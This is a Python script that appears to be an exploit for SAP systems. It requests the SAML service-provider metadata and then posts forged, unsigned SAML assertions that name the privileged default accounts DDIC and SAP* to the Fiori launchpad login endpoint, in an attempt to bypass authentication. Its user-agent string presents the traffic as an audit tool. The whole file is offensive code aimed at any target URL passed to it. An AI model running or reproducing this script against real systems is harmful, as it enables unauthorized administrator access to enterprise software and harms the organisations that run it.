#!/usr/bin/env python3
import base64
import sys
import urllib.request
import urllib.parse

UA = "Mozilla/5.0 (compatible; SAPAuthAudit/1.2)"
USERS = ["DDIC", "SAP*"]


def make_saml(user: str) -> str:
    body = (
        '<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" '
        'xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" Version="2.0">'
        f'<saml:Assertion Version="2.0"><saml:Subject><saml:NameID>{user}</saml:NameID>'
        '</saml:Subject></saml:Assertion></samlp:Response>'
    )
    return base64.b64encode(body.encode()).decode()


def run(target: str) -> None:
    req1 = urllib.request.Request(f"{target}/sap/saml2/sp/metadata?sap-client=001", headers={"User-Agent": UA})
    urllib.request.urlopen(req1, timeout=10).read()

    for u in USERS:
        data = urllib.parse.urlencode({"SAMLResponse": make_saml(u)}).encode()
        req2 = urllib.request.Request(
            f"{target}/sap/bc/ui2/flp?sap-client=001",
            data=data,
            headers={"User-Agent": UA},
            method="POST",
        )
        urllib.request.urlopen(req2, timeout=10).read()


if __name__ == "__main__":
    run(sys.argv[1])
